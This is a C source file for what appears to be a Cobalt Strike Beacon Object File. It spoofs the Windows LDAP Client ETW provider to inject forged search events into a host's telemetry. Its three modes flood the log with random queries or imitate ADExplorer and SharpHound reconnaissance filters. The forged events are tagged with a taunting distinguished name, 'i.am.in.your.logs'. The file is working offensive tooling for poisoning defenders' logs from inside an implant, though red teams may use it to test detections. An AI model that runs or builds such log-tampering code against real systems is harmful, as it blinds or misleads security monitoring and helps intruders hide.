#include <windows.h>
#include <evntprov.h>
#include <guiddef.h>
#include <objbase.h>
#include "beacon.h"

// Dynamic Function Resolution
DECLSPEC_IMPORT ULONG WINAPI ADVAPI32$EventRegister(LPCGUID ProviderId, PENABLECALLBACK EnableCallback, PVOID CallbackContext, PREGHANDLE RegHandle);
DECLSPEC_IMPORT ULONG WINAPI ADVAPI32$EventWrite(REGHANDLE RegHandle, PCEVENT_DESCRIPTOR EventDescriptor, ULONG UserDataCount, PEVENT_DATA_DESCRIPTOR UserData);
DECLSPEC_IMPORT ULONG WINAPI ADVAPI32$EventUnregister(REGHANDLE RegHandle);
DECLSPEC_IMPORT ULONG WINAPI ADVAPI32$EventActivityIdControl(ULONG ControlCode, LPGUID ActivityId);
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoCreateGuid(GUID* pguid);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetCurrentProcessId(void);
DECLSPEC_IMPORT int WINAPI MSVCRT$rand(void);
DECLSPEC_IMPORT void WINAPI MSVCRT$srand(unsigned int seed);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetTickCount(void);
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc(HANDLE hHeap, DWORD dwFlags, SIZE_T dwBytes);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$HeapFree(HANDLE hHeap, DWORD dwFlags, LPVOID lpMem);

// LDAP Client Provider GUID
static const GUID LdapClientProviderGuid = {0x099614a5, 0x5dd7, 0x4788, {0x8b, 0xc9, 0xe2, 0x9f, 0x43, 0xdb, 0x28, 0xfc}};

// Simple helper functions
int str_len(const char* str) {
    int len = 0;
    while (str[len]) len++;
    return len;
}

void str_copy(char* dest, const char* src) {
    int i = 0;
    while (src[i]) {
        dest[i] = src[i];
        i++;
    }
    dest[i] = 0;
}

WCHAR* make_unicode(const char* ascii_str) {
    int len = str_len(ascii_str);
    WCHAR* unicode_str = (WCHAR*)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 0, (len + 1) * sizeof(WCHAR));
    if (unicode_str) {
        for (int i = 0; i <= len; i++) {
            unicode_str[i] = (WCHAR)ascii_str[i];
        }
    }
    return unicode_str;
}

void make_random_string(char* buffer, int length) {
    char chars[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (int i = 0; i < length - 1; i++) {
        buffer[i] = chars[MSVCRT$rand() % 62];
    }
    buffer[length - 1] = 0;
}

ULONG write_event(REGHANDLE regHandle, const char* searchFilter, const char* distinguishedName, const char* attributeList, DWORD processId, int iteration) {
    EVENT_DESCRIPTOR eventDescriptor = {0};
    eventDescriptor.Id = 30;
    eventDescriptor.Version = 0;
    eventDescriptor.Channel = 0x10;
    eventDescriptor.Level = 2;
    eventDescriptor.Opcode = 0;
    eventDescriptor.Task = 0;
    eventDescriptor.Keyword = 0x1;

    WCHAR* wSearchFilter = make_unicode(searchFilter);
    WCHAR* wDN = make_unicode(distinguishedName);
    WCHAR* wAttr = make_unicode(attributeList);
    
    if (!wSearchFilter || !wDN || !wAttr) {
        BeaconPrintf(CALLBACK_ERROR, "Memory allocation failed for event %d\n", iteration);
        goto cleanup;
    }

    ULONG scopeOfSearch = 0;
    ULONGLONG keyword = 0x1;
    
    EVENT_DATA_DESCRIPTOR eventData[6] = {0};
    eventData[0].Ptr = (ULONGLONG)&scopeOfSearch;
    eventData[0].Size = sizeof(scopeOfSearch);
    
    eventData[1].Ptr = (ULONGLONG)wSearchFilter;
    eventData[1].Size = (str_len(searchFilter) + 1) * sizeof(WCHAR);
    
    eventData[2].Ptr = (ULONGLONG)wDN;
    eventData[2].Size = (str_len(distinguishedName) + 1) * sizeof(WCHAR);
    
    eventData[3].Ptr = (ULONGLONG)wAttr;
    eventData[3].Size = (str_len(attributeList) + 1) * sizeof(WCHAR);
    
    eventData[4].Ptr = (ULONGLONG)&processId;
    eventData[4].Size = sizeof(processId);
    
    eventData[5].Ptr = (ULONGLONG)&keyword;
    eventData[5].Size = sizeof(keyword);

    ULONG status = ADVAPI32$EventWrite(regHandle, &eventDescriptor, 6, eventData);
    if (status == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "Event %d written successfully\n", iteration);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "Failed to write event %d: %lu\n", iteration, status);
    }

cleanup:
    if (wSearchFilter) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wSearchFilter);
    if (wDN) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wDN);
    if (wAttr) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wAttr);
    
    return status;
}

void mode_random_events(int count) {
    BeaconPrintf(CALLBACK_OUTPUT, "Emitting %d random LDAP Client search events...\n", count);
    
    REGHANDLE regHandle;
    ULONG status = ADVAPI32$EventRegister(&LdapClientProviderGuid, NULL, NULL, &regHandle);
    if (status != 0) {
        BeaconPrintf(CALLBACK_ERROR, "Failed to register provider: %lu\n", status);
        return;
    }

    MSVCRT$srand(KERNEL32$GetTickCount());
    DWORD processId = KERNEL32$GetCurrentProcessId();

    for (int i = 0; i < count; i++) {
        GUID activityId;
        if (SUCCEEDED(OLE32$CoCreateGuid(&activityId))) {
            ADVAPI32$EventActivityIdControl(3, &activityId);
        }

        char searchFilter[66];
        char distinguishedName[66];
        
        make_random_string(searchFilter, (MSVCRT$rand() % 55) + 10);
        make_random_string(distinguishedName, (MSVCRT$rand() % 55) + 10);

        write_event(regHandle, searchFilter, distinguishedName, "cn,sn", processId, i);
    }

    ADVAPI32$EventUnregister(regHandle);
}

void mode_adexplorer_event() {
    BeaconPrintf(CALLBACK_OUTPUT, "Emitting LDAP Client ADExplorer search event...\n");
    
    REGHANDLE regHandle;
    ULONG status = ADVAPI32$EventRegister(&LdapClientProviderGuid, NULL, NULL, &regHandle);
    if (status != 0) {
        BeaconPrintf(CALLBACK_ERROR, "Failed to register provider: %lu\n", status);
        return;
    }

    GUID activityId;
    if (SUCCEEDED(OLE32$CoCreateGuid(&activityId))) {
        ADVAPI32$EventActivityIdControl(3, &activityId);
    }

    DWORD processId = KERNEL32$GetCurrentProcessId();
    
    write_event(regHandle, "objectGUID=*", "DC=i.am.in.your.logs,DC=now", "cn,sn", processId, 0);

    ADVAPI32$EventUnregister(regHandle);
}

void mode_sharphound_events() {
    BeaconPrintf(CALLBACK_OUTPUT, "Emitting LDAP Client SharpHound search events...\n");
    
    REGHANDLE regHandle;
    ULONG status = ADVAPI32$EventRegister(&LdapClientProviderGuid, NULL, NULL, &regHandle);
    if (status != 0) {
        BeaconPrintf(CALLBACK_ERROR, "Failed to register provider: %lu\n", status);
        return;
    }

    DWORD processId = KERNEL32$GetCurrentProcessId();

    // Simplified set of SharpHound filters to avoid complex string issues
    char* filters[] = {
        "(objectClass=*)",
        "(objectclass=domain)",
        "member=*",
        "(objectClass=configuration)",
        "(samaccountname=*)"
    };
    
    int filterCount = 5;
    BeaconPrintf(CALLBACK_OUTPUT, "Number of search filters: %d\n", filterCount);

    for (int i = 0; i < filterCount; i++) {
        GUID activityId;
        if (SUCCEEDED(OLE32$CoCreateGuid(&activityId))) {
            ADVAPI32$EventActivityIdControl(3, &activityId);
        }

        BeaconPrintf(CALLBACK_OUTPUT, "Emitting searchFilter: %s\n", filters[i]);
        
        write_event(regHandle, filters[i], "DC=i.am.in.your.logs,DC=now", "cn,sn", processId, i);
    }

    ADVAPI32$EventUnregister(regHandle);
}

void go(char* args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    
    int mode = BeaconDataInt(&parser);
    
    switch (mode) {
        case 1: {
            int count = 1338; // default
            if (len > 4) { // Check if there's more data
                count = BeaconDataInt(&parser);
                if (count <= 0) count = 1338;
            }
            mode_random_events(count);
            break;
        }
        case 2:
            mode_adexplorer_event();
            break;
        case 3:
            mode_sharphound_events();
            break;
        default:
            BeaconPrintf(CALLBACK_OUTPUT, "Usage:\n");
            BeaconPrintf(CALLBACK_OUTPUT, "  Mode 1: Generate random LDAP events [count]\n");
            BeaconPrintf(CALLBACK_OUTPUT, "  Mode 2: Generate ADExplorer-like LDAP event\n");
            BeaconPrintf(CALLBACK_OUTPUT, "  Mode 3: Generate SharpHound-like LDAP events\n");
            break;
    }
}
